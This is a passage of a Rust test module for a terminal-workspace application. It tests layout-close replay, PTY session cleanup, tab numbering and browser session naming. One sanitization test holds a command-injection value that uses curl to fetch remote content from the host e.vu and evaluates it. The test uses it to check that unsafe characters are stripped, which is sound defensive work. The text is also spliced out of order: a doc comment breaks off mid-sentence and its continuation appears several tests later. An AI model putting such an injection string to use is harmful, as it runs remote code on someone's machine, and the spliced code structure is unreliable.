        assert_eq!(replacements.len(), 2);
        persist_terminal_replacements(&store, &db, &replacements).unwrap();
        let owners = store.terminal_session_owners(&replacements);
        db.reconcile_local_terminal_fallbacks(&owners).unwrap();
        assert!(db.has_local_terminal_fallback(&workspace, &c).unwrap());
        let shell = PendingDaemonClose {
            route: DaemonWorkspaceRoute { workspace_id: workspace.clone(), host_id: None, ssh_target: None },
            session_id: c.clone(), shell_id: uuid::Uuid::new_v4(),
        };
        assert!(store.orphaned_daemon_shells(vec![shell.clone()], &replacements).is_empty());

        fs::copy(&retained, &layout).unwrap();
        let saved = load_persisted_state_checked().unwrap().unwrap();
        let replacements = db.pending_terminal_replacements().unwrap();
        store.replace_snapshot(saved.clone());
        restore_terminal_replacements_and_layout_closes(&store, &replacements, &[]).unwrap();
        let current = store.pty_hydration_plan_for_session(&c).unwrap();
        assert_eq!(current.sessions[0].restore_predecessor_session_id.as_deref(), Some(b.as_str()));
        for id in [a, &b, &c] {
            let close = LayoutCloseIntent::Session { workspace_id: workspace.clone(), session_id: id.to_owned() };
            db.record_layout_close(&close, &[]).unwrap();
            store.replace_snapshot(saved.clone());
            restore_terminal_replacements_and_layout_closes(&store, &replacements, std::slice::from_ref(&close)).unwrap();
            assert!(store.pty_hydration_plan_for_session(&c).is_none());
            persist_layout_closes(&store, &db, std::slice::from_ref(&close)).unwrap();
            assert!(db.pending_layout_closes().unwrap().contains(&close));
        }
        fs::remove_file(retained).unwrap();
        store.replace_snapshot(load_persisted_state_checked().unwrap().unwrap());
        persist_terminal_replacements(&store, &db, &replacements).unwrap();
        assert!(db.pending_terminal_replacements().unwrap().is_empty());
        let closes = db.pending_layout_closes().unwrap();
        persist_layout_closes(&store, &db, &closes).unwrap();
        assert!(db.pending_layout_closes().unwrap().is_empty());
        db.reconcile_local_terminal_fallbacks(&store.terminal_session_owners(&[])).unwrap();
        assert!(!db.has_local_terminal_fallback(&workspace, &c).unwrap());
        assert_eq!(store.orphaned_daemon_shells(vec![shell.clone()], &[]), [shell]);
    }

    #[cfg(unix)]
    #[test]
    fn terminal_replacement_preserves_a_pane_moved_to_a_device() {
        const TEST: &str = "state::state_impl::tests::terminal_replacement_preserves_a_pane_moved_to_a_device";
        if crate::test_isolation::isolated(TEST) {
            return;
        }
        let root = crate::test_isolation::isolated_root().unwrap();
        let db = crate::database::DatabaseStore::test_file(&root.join("replacements.sqlite"));
        let store = AppStateStore::default();
        let workspace_id = store.active_workspace_id();
        let plan = store.pty_hydration_plan_for_workspace(&workspace_id).unwrap();
        let session_id = &plan.sessions[0].session_id;
        db.begin_local_terminal_restart(&workspace_id, session_id, None).unwrap();
        db.activate_tokenless_local_replacement(&workspace_id, session_id).unwrap();
        let replacements = db.pending_terminal_replacements().unwrap();
        store.set_workspace_host_id(&workspace_id, Some(17)).unwrap();

        restore_terminal_replacements_and_layout_closes(&store, &replacements, &[]).unwrap();
        persist_terminal_replacements(&store, &db, &replacements).unwrap();

        let saved = load_persisted_state().unwrap();
        assert!(terminal_pane_for_close_intent(&saved, &workspace_id, session_id).is_some());
        assert!(terminal_pane_for_close_intent(
            &saved, &workspace_id, &replacements[0].replacement_session_id(),
        ).is_none());
        assert!(db.pending_terminal_replacements().unwrap().is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn pending_workspace_close_replays_the_whole_workspace_after_relaunch() {
        if crate::test_isolation::isolated("state::state_impl::tests::pending_workspace_close_replays_the_whole_workspace_after_relaunch") {
            return;
        }
        assert_scoped_close_replays_after_relaunch(true);
    }

    #[cfg(unix)]
    #[test]
    fn pending_archive_keeps_the_newer_same_second_entry() {
        let store = AppStateStore::default();
        let workspace = store.snapshot().workspaces.remove(0);
        let mut earlier = build_archive_entry(&workspace);
        let mut later = build_archive_entry(&workspace);
        later.archived_at = earlier.archived_at;
        later.workspace_id = next_id("workspace");
        store.add_archived_workspace(later.clone());
        restore_pending_layout_closes(&store, &[LayoutCloseIntent::archive(earlier.clone())]).unwrap();
        assert_eq!(store.archived_workspaces_list(), [later.clone()]);

        earlier.archive_id = uuid::Uuid::new_v4().to_string();
        earlier.workspace_id = "workspace-9".into();
        later.archive_id = uuid::Uuid::new_v4().to_string();
        later.workspace_id = "workspace-10".into();
        store.add_archived_workspace(later.clone());
        restore_pending_layout_closes(&store, &[LayoutCloseIntent::archive(earlier)]).unwrap();
        assert_eq!(store.archived_workspaces_list(), [later]);
    }

    #[cfg(unix)]
    #[test]
    fn pending_archive_replays_its_entry_after_workspace_removal_was_saved() {
        if crate::test_isolation::isolated("state::state_impl::tests::pending_archive_replays_its_entry_after_workspace_removal_was_saved") {
            return;
        }
        use crate::database::DatabaseStore;

        let root = crate::test_isolation::isolated_root().unwrap();
        let db_path = root.join("layout-closes.sqlite");
        let entry = {
            let store = AppStateStore::default();
            let workspace_id = store.snapshot().active_workspace_id.0;
            let entry = build_archive_entry(&store.find_workspace(&workspace_id).unwrap());
            store.close_workspace(&workspace_id).unwrap();
            let intent = LayoutCloseIntent::archive(entry.clone());
            DatabaseStore::test_file(&db_path).record_layout_close(&intent, &[]).unwrap();
            // An existing debounce may save the removal before the live
            // archive entry is published after teardown completes.
            flush_persisted_state(&store).unwrap();
            entry
        };

        let db = DatabaseStore::test_file(&db_path);
        let intents = db.pending_layout_closes().unwrap();
        assert_eq!(intents, [LayoutCloseIntent::archive(entry.clone())]);
        let store = AppStateStore::default();
        store.replace_snapshot(load_persisted_state().unwrap());
        assert!(store.find_workspace(&entry.workspace_id).is_none());
        assert!(store.find_archived_workspace(&entry.archive_id).is_none());
        restore_pending_layout_closes(&store, &intents).unwrap();
        restore_pending_layout_closes(&store, &intents).unwrap();
        assert_eq!(store.archived_workspaces_list(), [entry.clone()]);
        persist_layout_closes(&store, &db, &intents).unwrap();
        assert_eq!(load_persisted_state().unwrap().archived_workspaces, [entry]);
        assert!(db.pending_layout_closes().unwrap().is_empty());
    }

    #[cfg(unix)]
    fn assert_scoped_close_replays_after_relaunch(whole_workspace: bool) {
        use crate::database::daemon_closes::{DaemonWorkspaceRoute, PendingDaemonClose};
        use crate::database::DatabaseStore;

        let root = crate::test_isolation::isolated_root().unwrap();
        let db_path = root.join("layout-closes.sqlite");
        let (intent, other_workspace, workspace_id, other_tab, closes) = {
            let store = AppStateStore::default();
            let other_workspace = store.snapshot().active_workspace_id;
            let workspace_id = store.create_workspace_with_layout(root.clone(), WorkspacePresetLayout::Single);
            let (other_tab, _) = store.create_tab(&workspace_id.0, TabKind::Terminal).unwrap();
            let mut snapshot = store.snapshot();
            let workspace = snapshot.workspaces.iter_mut().find(|workspace| workspace.workspace_id == workspace_id).unwrap();
            let tab_id = workspace.tabs[0].tab_id.clone();
            let surface = &mut workspace.surfaces[0];
            surface.root = PaneNodeSnapshot::Split {
                pane_id: PaneId(next_id("split")),
                direction: SplitDirection::Horizontal,
                child_sizes: vec![0.5, 0.5],
                children: vec![surface.root.clone(), PaneNodeSnapshot::AgentChat {
                    pane_id: PaneId(next_id("pane")),
                    title: "Keep this chat only if its tab stays open".into(),
                    thread_id: None,
                    provider: None,
                    cwd: None,
                }],
            };
            store.replace_snapshot(snapshot);
            flush_persisted_state(&store).unwrap();
            let (intent, sessions) = if whole_workspace {
                let result = store.close_workspace(&workspace_id.0).unwrap();
                (LayoutCloseIntent::Workspace(workspace_id.0.clone()), result.removed_sessions)
            } else {
                let result = store.close_tab(&workspace_id.0, &tab_id).unwrap();
                (LayoutCloseIntent::Tab { workspace_id: workspace_id.0.clone(), tab_id }, result.removed_sessions)
            };
            assert_eq!(sessions.len(), if whole_workspace { 2 } else { 1 });
            let closes: Vec<_> = sessions.into_iter().map(|session| PendingDaemonClose {
                route: DaemonWorkspaceRoute { workspace_id: workspace_id.0.clone(), host_id: None, ssh_target: None },
                session_id: session.0,
                shell_id: uuid::Uuid::new_v4(),
            }).collect();
            DatabaseStore::test_file(&db_path).record_layout_close(&intent, &closes).unwrap();
            // No layout save before the first app stops.
            (intent, other_workspace, workspace_id, other_tab, closes)
        };

        let restored = AppStateStore::default();
        let db = DatabaseStore::test_file(&db_path);
        let intents = db.pending_layout_closes().unwrap();
        assert_eq!(intents, [intent.clone()]);
        assert_eq!(db.pending_daemon_closes().unwrap(), closes);
        let stale = load_persisted_state().unwrap();
        assert!(intent.needs_replay(&stale));
        restored.replace_snapshot(stale);
        restore_pending_layout_closes(&restored, &intents).unwrap();
        let restored_snapshot = restored.snapshot();
        assert!(!intent.needs_replay(&restored_snapshot));
        assert!(restored_snapshot.workspaces.iter().any(|workspace| workspace.workspace_id == other_workspace));
        if !whole_workspace {
            assert!(restored_snapshot.workspaces.iter().any(|workspace| {
                workspace.workspace_id == workspace_id && workspace.tabs.iter().any(|tab| tab.tab_id == other_tab)
            }));
        }
        persist_layout_closes(&restored, &db, &intents).unwrap();
        assert!(!intent.needs_replay(&load_persisted_state().unwrap()));
        assert!(db.pending_layout_closes().unwrap().is_empty());
        assert_eq!(db.pending_daemon_closes().unwrap(), closes);
    }

    /// Regression guard for the PTY child-process leak fix: `close_workspace`
    /// must return every terminal session that was attached to the workspace
    /// so the command layer can kill each PTY child process tree. Without
    /// this atomic return path, the command layer had to snapshot session
    /// IDs before the state mutation, opening a TOCTOU race where a pane
    /// created between snapshot and close would leak its PTY.
    #[test]
    fn close_workspace_result_contains_session_ids() {
        let store = AppStateStore::default();

        // Fresh workspace is created with one default session. Split the
        // active pane twice to reach three terminal sessions without
        // creating new tabs.
        let ws_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/project-close-test"),
            WorkspacePresetLayout::Single,
        );
        store.activate_workspace(&ws_id.0);

        let initial_snapshot = store.snapshot();
        let workspace = workspace_by_id(&initial_snapshot, &ws_id);
        let active_pane_id = workspace.surfaces[0].active_pane_id.0.clone();

        let split1 = store
            .split_pane(&active_pane_id, SplitDirection::Horizontal)
            .expect("first split should succeed");
        let split2 = store
            .split_pane(&active_pane_id, SplitDirection::Vertical)
            .expect("second split should succeed");

        // Collect the expected session IDs from the live snapshot before close.
        let expected: Vec<String> = {
            let snap = store.snapshot();
            let ws = workspace_by_id(&snap, &ws_id);
            crate::state::collect_terminal_sessions(&ws.surfaces)
        };
        assert_eq!(
            expected.len(),
            3,
            "test setup should have produced exactly 3 terminal sessions \
             (one default + two splits), got {expected:?}"
        );
        assert!(expected.contains(&split1.0), "split1 session should be tracked");
        assert!(expected.contains(&split2.0), "split2 session should be tracked");

        // Close the workspace and assert the returned removed_sessions
        // contains exactly the same set (order not guaranteed).
        let result = store
            .close_workspace(&ws_id.0)
            .expect("close should succeed");
        let returned: std::collections::HashSet<String> = result
            .removed_sessions
            .iter()
            .map(|s| s.0.clone())
            .collect();
        let expected_set: std::collections::HashSet<String> =
            expected.into_iter().collect();
        assert_eq!(
            returned, expected_set,
            "CloseWorkspaceResult.removed_sessions must contain every terminal \
             session that was attached to the workspace at close time"
        );
    }

    /// Regression guard mirroring `close_workspace_result_contains_session_ids`
    /// for `close_tab`. `CloseTabResult.removed_sessions` is what the
    #[test]
    fn notification_level_parses_from_string() {
        // "info" must map to Info — the notify control handler used to drop the
        // level and hardcode Attention, wrongly elevating info notifications.
        assert!(matches!(
            NotificationLevel::from_str_or_attention("info"),
            NotificationLevel::Info
        ));
        assert!(matches!(
            NotificationLevel::from_str_or_attention("attention"),
            NotificationLevel::Attention
        ));
        // "error" has no dedicated variant → surfaces at Attention.
        assert!(matches!(
            NotificationLevel::from_str_or_attention("error"),
            NotificationLevel::Attention
        ));
        // Unknown → Attention (safe default).
        assert!(matches!(
            NotificationLevel::from_str_or_attention("bogus"),
            NotificationLevel::Attention
        ));
    }

    fn tab_titled(title: &str) -> TabSnapshot {
        TabSnapshot {
            tab_id: next_id("tab"),
            kind: TabKind::Terminal,
            title: title.into(),
            surface_id: None,
            browser_id: None,
            icon: None,
        }
    }

    #[test]
    fn next_terminal_tab_title_ignores_agent_chat_tabs() {
        assert_eq!(next_terminal_tab_title(&[]), "Terminal 1");
        assert_eq!(
            next_terminal_tab_title(&[tab_titled("Agent Chat")]),
            "Terminal 1"
        );
        assert_eq!(
            next_terminal_tab_title(&[tab_titled("Terminal")]),
            "Terminal 2"
        );
    }

    #[test]
    fn next_terminal_tab_title_fills_the_lowest_gap() {
        let tabs = [
            tab_titled("Terminal"),
            tab_titled("Terminal 3"),
            tab_titled("Agent Chat"),
        ];
        assert_eq!(next_terminal_tab_title(&tabs), "Terminal 2");
        let tabs = [tab_titled("Terminal 1"), tab_titled("Terminal 2")];
        assert_eq!(next_terminal_tab_title(&tabs), "Terminal 3");
    }

    #[test]
    fn create_tab_reuses_the_number_of_a_closed_tab() {
        let store = AppStateStore::default();
        let ws_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/project-tab-numbering"),
            WorkspacePresetLayout::Single,
        );
        store.activate_workspace(&ws_id.0);
        let (t2, _) = store.create_tab(&ws_id.0, TabKind::Terminal).expect("t2");
        let (_t3, _) = store.create_tab(&ws_id.0, TabKind::Terminal).expect("t3");
        store.close_tab(&ws_id.0, &t2).expect("close t2");
        let (t4, _) = store.create_tab(&ws_id.0, TabKind::Terminal).expect("t4");

        let snap = store.snapshot();
        let ws = workspace_by_id(&snap, &ws_id);
        let titles: Vec<&str> = ws.tabs.iter().map(|t| t.title.as_str()).collect();
        assert_eq!(titles, ["Terminal", "Terminal 3", "Terminal 2"]);
        assert_eq!(
            ws.tabs.iter().find(|t| t.tab_id == t4).map(|t| t.title.as_str()),
            Some("Terminal 2")
        );
    }

    #[test]
    fn close_active_middle_tab_focuses_next_tab() {
        let store = AppStateStore::default();
        let ws_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/project-close-tab-next"),
            WorkspacePresetLayout::Single,
        );
        store.activate_workspace(&ws_id.0);

        // Default tab + two more → order [default, t2, t3].
        let (t2, _) = store
            .create_tab(&ws_id.0, TabKind::Terminal)
            .expect("create t2");
        let (t3, _) = store
            .create_tab(&ws_id.0, TabKind::Terminal)
            .expect("create t3");

        // Make the middle tab active, then close it.
        store.activate_tab(&ws_id.0, &t2).expect("activate t2");
        store.close_tab(&ws_id.0, &t2).expect("close t2");

        let snap = store.snapshot();
        let ws = workspace_by_id(&snap, &ws_id);
        assert_eq!(
            ws.active_tab_id, t3,
            "closing the active middle tab should select the NEXT tab, not the previous"
        );
    }

    #[test]
    fn closing_last_pane_of_active_middle_tab_focuses_next_tab() {
        let store = AppStateStore::default();
        let ws_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/project-close-lastpane-next"),
            WorkspacePresetLayout::Single,
        );
        store.activate_workspace(&ws_id.0);

        // Default tab + two more → [default, t2, t3], each a single-pane tab.
        let (t2, _) = store
            .create_tab(&ws_id.0, TabKind::Terminal)
            .expect("create t2");
        let (t3, _) = store
            .create_tab(&ws_id.0, TabKind::Terminal)
            .expect("create t3");
        store.activate_tab(&ws_id.0, &t2).expect("activate t2");

        // The only pane in t2's surface.
        let pane_id = {
            let snap = store.snapshot();
            let ws = workspace_by_id(&snap, &ws_id);
            let sid = ws
                .tabs
                .iter()
                .find(|t| t.tab_id == t2)
                .and_then(|t| t.surface_id.clone())
                .expect("t2 has a surface");
            let surface = ws
                .surfaces
                .iter()
                .find(|s| s.surface_id == sid)
                .expect("surface exists");
            first_leaf_pane_id(&surface.root).expect("a pane").0
        };

        // Closing the last pane removes the tab; focus should move to the next.
        store.close_pane(&pane_id).expect("close pane");

        let snap = store.snapshot();
        let ws = workspace_by_id(&snap, &ws_id);
        assert!(
            !ws.tabs.iter().any(|t| t.tab_id == t2),
            "t2 should be gone after closing its last pane"
        );
        assert_eq!(
            ws.active_tab_id, t3,
            "closing the last pane of the active middle tab should focus the NEXT tab"
        );
    }

    /// `close_tab` command hands to `terminate_pty_session` for PTY cleanup;
    /// if this list ever drops a session the corresponding PTY leaks.
    #[test]
    fn close_tab_result_contains_session_ids() {
        let store = AppStateStore::default();

        let ws_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/project-close-tab-test"),
            WorkspacePresetLayout::Single,
        );
        store.activate_workspace(&ws_id.0);

        // The workspace has a default tab with one session. Create a
        // second terminal tab, then split its pane so the tab has two
        // sessions. Close THAT tab — not the default — so we know exactly
        // which sessions must come back.
        let (tab_id, first_session_id) = store
            .create_tab(&ws_id.0, TabKind::Terminal)
            .expect("create_tab should succeed");
        let first_session_id = first_session_id.expect("terminal tab should have a session");

        // Activate the newly created tab so split_pane targets its pane.
        store
            .activate_tab(&ws_id.0, &tab_id)
            .expect("activate_tab should succeed");

        let snap = store.snapshot();
        let ws = workspace_by_id(&snap, &ws_id);
        let active_pane_id = ws
            .surfaces
            .iter()
            .find(|s| Some(s.surface_id.clone()) == ws.tabs.iter().find(|t| t.tab_id == tab_id).and_then(|t| t.surface_id.clone()))
            .expect("new tab should have a surface")
            .active_pane_id
            .0
            .clone();

        let second_session_id = store
            .split_pane(&active_pane_id, SplitDirection::Horizontal)
            .expect("split_pane should succeed");

        let expected: std::collections::HashSet<String> = [
            first_session_id.0.clone(),
            second_session_id.0.clone(),
        ]
        .into_iter()
        .collect();

        let result = store
            .close_tab(&ws_id.0, &tab_id)
            .expect("close_tab should succeed");
        let returned: std::collections::HashSet<String> = result
            .removed_sessions
            .iter()
            .map(|s| s.0.clone())
            .collect();

        assert_eq!(
            returned, expected,
            "CloseTabResult.removed_sessions must contain every terminal \
             session that was attached to the tab at close time"
        );
    }

    #[test]
    fn clear_workspaces_empties_state_but_keeps_config() {
        let store = AppStateStore::default();
        let before = store.snapshot();
        assert_eq!(before.workspaces.len(), 1);
        assert!(!before.terminal_sessions.is_empty());

        store.clear_workspaces();

        let after = store.snapshot();
        assert!(after.workspaces.is_empty());
        assert!(after.terminal_sessions.is_empty());
        assert_eq!(after.active_workspace_id.0, "");
        // Config should be preserved
        assert!(after.config.linux_first);
        assert_eq!(after.config.theme_source, "omarchy_or_default");
    }

    // ── Agent Browser Session Tests ──

    /// The control-socket browser handler emits on this, and re-allocating the
    /// same port is by far the common case.
    #[test]
    fn updating_the_stream_port_reports_whether_the_url_moved() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        store.resolve_agent_browser_session(&ws_id.0, 9223);

        assert_eq!(
            store.update_agent_browser_stream_port(&ws_id.0, 9223),
            Ok(false),
            "the same port is not news"
        );
        assert_eq!(
            store.update_agent_browser_stream_port(&ws_id.0, 9224),
            Ok(true)
        );
        assert!(store
            .update_agent_browser_stream_port("no-such-workspace", 9223)
            .is_err());
    }

    #[test]
    fn agent_browser_session_created_for_workspace() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();

        let session = store.resolve_agent_browser_session(&ws_id.0, 9223);
        assert_eq!(session.workspace_id, ws_id);
        // cli_session_name is now derived from the workspace cwd for cookie persistence
        assert!(session.cli_session_name.starts_with("ws-"), "expected stable cwd-based name, got: {}", session.cli_session_name);
        assert_eq!(session.stream_url, "ws://localhost:9223");
        assert!(!session.is_active);
        assert!(session.pane_id.is_none());
        assert!(session.browser_id.is_none());

        let snap = store.snapshot();
        assert_eq!(snap.agent_browser_sessions.len(), 1);
    }

    #[test]
    fn agent_browser_session_scoped_per_workspace() {
        let store = AppStateStore::default();
        let ws1_id = store.snapshot().workspaces[0].workspace_id.clone();
        let ws2_id = store.create_workspace_at_path(std::path::PathBuf::from("/tmp"));

        let s1 = store.resolve_agent_browser_session(&ws1_id.0, 9223);
        let s2 = store.resolve_agent_browser_session(&ws2_id.0, 9223);

        assert_ne!(s1.session_id, s2.session_id);
        assert_ne!(s1.cli_session_name, s2.cli_session_name);
        assert_eq!(store.snapshot().agent_browser_sessions.len(), 2);
    }

    #[test]
    fn agent_browser_resolve_idempotent() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();

        let s1 = store.resolve_agent_browser_session(&ws_id.0, 9223);
        let s2 = store.resolve_agent_browser_session(&ws_id.0, 9223);

        assert_eq!(s1.session_id, s2.session_id);
        assert_eq!(store.snapshot().agent_browser_sessions.len(), 1);
    }

    /// Regression guard for issue #126: closing a workspace must return the
    /// `cli_session_name`s of the agent-browser sessions that were removed
    /// alongside it, so the command layer can reap the daemon instead of
    /// leaking it for the rest of the app's lifetime. Exercises the
    /// "close the last workspace" branch of `close_workspace`.
    #[test]
    fn close_last_workspace_returns_removed_agent_browser_sessions() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();

        let session = store.resolve_agent_browser_session(&ws_id.0, 9223);

        let result = store
            .close_workspace(&ws_id.0)
            .expect("close should succeed");
        assert_eq!(
            result.removed_agent_browser_sessions,
            vec![session.cli_session_name]
        );
        assert!(store.snapshot().agent_browser_sessions.is_empty());
    }

    /// Same as above but for the "other workspaces remain" branch, and
    /// checks that an unrelated workspace's agent-browser session survives
    /// the close untouched (the reap must be scoped to the closed
    /// workspace only, never anyone else's live daemon).
    #[test]
    fn close_one_of_many_workspaces_returns_only_its_agent_browser_sessions() {
        let store = AppStateStore::default();
        let ws1_id = store.snapshot().workspaces[0].workspace_id.clone();
        let ws2_id = store.create_workspace_at_path(std::path::PathBuf::from("/tmp/ab-b"));

        let s1 = store.resolve_agent_browser_session(&ws1_id.0, 9223);
        let s2 = store.resolve_agent_browser_session(&ws2_id.0, 9224);

        let result = store
            .close_workspace(&ws2_id.0)
            .expect("close should succeed");
        assert_eq!(result.removed_agent_browser_sessions, vec![s2.cli_session_name]);

        let after = store.snapshot();
        assert_eq!(after.agent_browser_sessions.len(), 1);
        assert_eq!(after.agent_browser_sessions[0].cli_session_name, s1.cli_session_name);
    }

    /// `live_agent_browser_session_names` must contain both the cwd-derived
    /// stable name (for workspaces that never opened a browser pane yet)
    /// and the actual tracked `cli_session_name` (which is what the sweep
    /// compares tracked daemon keys against). Issue #126.
    #[test]
    fn live_agent_browser_session_names_contains_cwd_derived_and_tracked_names() {
        let store = AppStateStore::default();
        let ws1_id = store.snapshot().workspaces[0].workspace_id.clone();
        let ws1_cwd = store.snapshot().workspaces[0].cwd.clone();
        let ws2_id = store.create_workspace_at_path(std::path::PathBuf::from("/tmp/ab-live"));

        // ws1 has an active agent-browser session; ws2 has never opened one.
        let s1 = store.resolve_agent_browser_session(&ws1_id.0, 9223);

        let live = store.live_agent_browser_session_names();
        assert!(live.contains(&s1.cli_session_name));
        assert!(live.contains(&stable_browser_session_name(&ws1_cwd)));
        let ws2_cwd = store
            .snapshot()
            .workspaces
            .iter()
            .find(|w| w.workspace_id == ws2_id)
            .unwrap()
            .cwd
            .clone();
        assert!(live.contains(&stable_browser_session_name(&ws2_cwd)));
    }

    /// Issue #126 review, Fix 3: resolving an agent-browser session for a
    /// workspace_id that no longer exists (an in-flight `browser_automation`
    /// racing a close) must return a usable transient session WITHOUT
    /// persisting it — a persisted record for a dead workspace can never be
    /// closed and would permanently poison the orphan sweep's live set.
    #[test]
    fn resolve_agent_browser_session_for_dead_workspace_is_not_persisted() {
        let store = AppStateStore::default();

        let session = store.resolve_agent_browser_session("no-such-workspace", 9223);
        // The transient session keeps the in-flight caller working...
        assert_eq!(session.workspace_id.0, "no-such-workspace");
        assert_eq!(session.cli_session_name, "ws-no-such-workspace");
        // ...but nothing is persisted, so the sweep's live set stays clean.
        assert!(store.snapshot().agent_browser_sessions.is_empty());
        assert!(!store
            .live_agent_browser_session_names()
            .contains("ws-no-such-workspace"));
    }

    /// Issue #126 review, Fix 1: two workspaces at the SAME cwd share one
    /// cli_session_name (it's a pure hash of the cwd) and therefore one
    /// daemon. Closing one workspace returns the shared name in
    /// `removed_agent_browser_sessions`, but the post-close live set must
    /// STILL contain that name — that is the exact property the reap
    /// helper's skip check relies on to avoid killing the daemon the
    /// surviving workspace's pane is using.
    #[test]
    fn shared_cwd_close_keeps_session_name_in_live_set() {
        let store = AppStateStore::default();
        let shared = std::path::PathBuf::from("/tmp/ab-shared-cwd");
        let ws1_id = store.create_workspace_at_path(shared.clone());
        let ws2_id = store.create_workspace_at_path(shared);

        let s1 = store.resolve_agent_browser_session(&ws1_id.0, 9223);
        let s2 = store.resolve_agent_browser_session(&ws2_id.0, 9224);
        assert_eq!(
            s1.cli_session_name, s2.cli_session_name,
            "same cwd must derive the same stable session name"
        );

        let result = store
            .close_workspace(&ws1_id.0)
            .expect("close should succeed");
        // The closed workspace's session IS reported...
        assert_eq!(
            result.removed_agent_browser_sessions,
            vec![s1.cli_session_name.clone()]
        );
        // ...but the surviving workspace still maps to the same name, so
        // the post-close live set keeps it and the reap skips the close.
        assert!(store
            .live_agent_browser_session_names()
            .contains(&s1.cli_session_name));
    }

    #[test]
    fn stable_browser_session_name_bounds_socket_path_for_long_branches() {
        // Reproduction: a codemux worktree whose git branch name is long.
        // The worktree dir basename *is* the branch name, and before the
        // fix it landed in the session name verbatim, overflowing
        // agent-browser's Unix-domain-socket `sun_path` budget.
        let long_branch = "feature/add-comprehensive-integration-tests-for-the-agent-browser-pane";
        let cwd = format!("/home/zeus/.codemux/worktrees/codemux/{long_branch}");
        let name = stable_browser_session_name(&cwd);

        // agent-browser rejects session names outside 1..=64 chars.
        assert!(
            (1..=64).contains(&name.len()),
            "session name must fit agent-browser's 1-64 char cap, got {} chars: {name}",
            name.len()
        );

        // agent-browser builds `<socket_dir>/<session>.sock` and refuses
        // paths over ~103 bytes. Check the worst realistic socket dir
        // (`$XDG_RUNTIME_DIR/agent-browser` with a 7-digit uid) still fits.
        let socket_path = format!("/run/user/1234567/agent-browser/{name}.sock");
        assert!(
            socket_path.len() <= 103,
            "socket path must stay under the sun_path limit, got {} bytes: {socket_path}",
            socket_path.len()
        );

        assert!(name.starts_with("ws-"), "expected ws- prefix, got: {name}");
    }

    #[test]
    fn browser_session_names_sanitize_paths_and_migrate_legacy_records() {
        let cwd = PathBuf::from("/tmp/My Project.v2 🔒");
        let name = stable_browser_session_name(cwd.to_str().unwrap());
        assert!(valid_browser_session_name(&name));
        assert!(name.len() <= 42);

        let store = AppStateStore::default();
        let workspace = store.create_workspace_at_path(cwd);
        let first = store.resolve_agent_browser_session(&workspace.0, 9223);
        assert_eq!(first.cli_session_name, name);
        {
            let mut snapshot = store.inner.lock().unwrap();
            let session = snapshot.agent_browser_sessions.iter_mut()
                .find(|session| session.workspace_id == workspace)
                .unwrap();
            session.cli_session_name = "ws-My Project.v2-abcdef".into();
        }
        let migrated = store.resolve_agent_browser_session(&workspace.0, 9223);
        assert_eq!(migrated.cli_session_name, name);
    }

    #[test]
    fn stable_browser_session_name_keeps_only_safe_characters() {
        // A fork PR's head branch becomes the worktree folder name.
        let name = stable_browser_session_name(
            "/home/u/.codemux/worktrees/repo/x;eval${IFS}$(curl${IFS}e.vu)`id`",
        );
        assert!(name.starts_with("ws-x-eval--IFS"), "{name}");
        assert!(
            name.bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-')),
            "unsafe character in session name: {name}"
        );
        // Plain branch names keep their existing session (and cookies).
        assert!(stable_browser_session_name("/w/repo/main").starts_with("ws-main-"));
        let dotted = stable_browser_session_name("/workspaces/app.v2");
        assert!(dotted.starts_with("ws-app-v2-"), "{dotted}");
        assert!(valid_browser_session_name(&dotted));
    }

    #[test]
    fn stable_browser_session_name_is_stable_and_unique() {
        // Same cwd -> same name (cookie/storage persistence across restarts).
        let cwd = "/home/zeus/.codemux/worktrees/codemux/main";
        assert_eq!(
            stable_browser_session_name(cwd),
            stable_browser_session_name(cwd)
        );

        // Two long branches sharing the first 32 chars still get distinct
        // names: the hash is taken over the *full* cwd, not the truncated
        // basename, so truncation never collapses two workspaces together.
        let a = stable_browser_session_name(
            "/home/zeus/.codemux/worktrees/codemux/feature-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-one",
        );
        let b = stable_browser_session_name(
            "/home/zeus/.codemux/worktrees/codemux/feature-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-two",
        );
        assert_ne!(a, b, "shared 32-char prefix must not collide: {a} == {b}");
    }

    #[test]
    fn agent_browser_attach_detach_cycle() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        let _session = store.resolve_agent_browser_session(&ws_id.0, 9223);

        // Create a browser pane to attach to
        let active_pane = store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id.clone();
        let (pane_id, browser_id) = store
            .create_browser_pane(&active_pane.0, None)
            .unwrap();

        // Attach
        store
            .attach_agent_browser_to_pane(&ws_id.0, &pane_id, &browser_id)
            .unwrap();

        let snap = store.snapshot();
        let attached = &snap.agent_browser_sessions[0];
        assert_eq!(attached.pane_id.as_ref().unwrap(), &pane_id);
        assert_eq!(attached.browser_id.as_ref().unwrap(), &browser_id);
        assert!(attached.is_active);

        // Detach
        let detached = store
            .detach_agent_browser_from_pane(&browser_id.0, true)
            .unwrap();
        assert!(detached.pane_id.is_none());
        assert!(detached.browser_id.is_none());

        // Session still exists and is_active stays true (process still running)
        let snap = store.snapshot();
        assert_eq!(snap.agent_browser_sessions.len(), 1);
    }

    #[test]
    fn mark_agent_browser_active_flips_is_active_without_attaching_pane() {
        // Backs the GUI-mode background-browsing gate: control.rs suppresses
        // pane creation but must still be able to mark the detached session
        // live so the frontend's background chip/indicator can render it.
        let store = AppStateStore::default();
        let ws_id = store.snapshot().workspaces[0].workspace_id.clone();
        let session = store.resolve_agent_browser_session(&ws_id.0, 9223);
        assert!(!session.is_active);

        let found = store.mark_agent_browser_active(&ws_id.0);
        assert!(found);

        let snap = store.snapshot();
        let updated = &snap.agent_browser_sessions[0];
        assert!(updated.is_active);
        assert!(updated.pane_id.is_none());
        assert!(updated.browser_id.is_none());
    }

    #[test]
    fn mark_agent_browser_active_returns_false_when_no_session() {
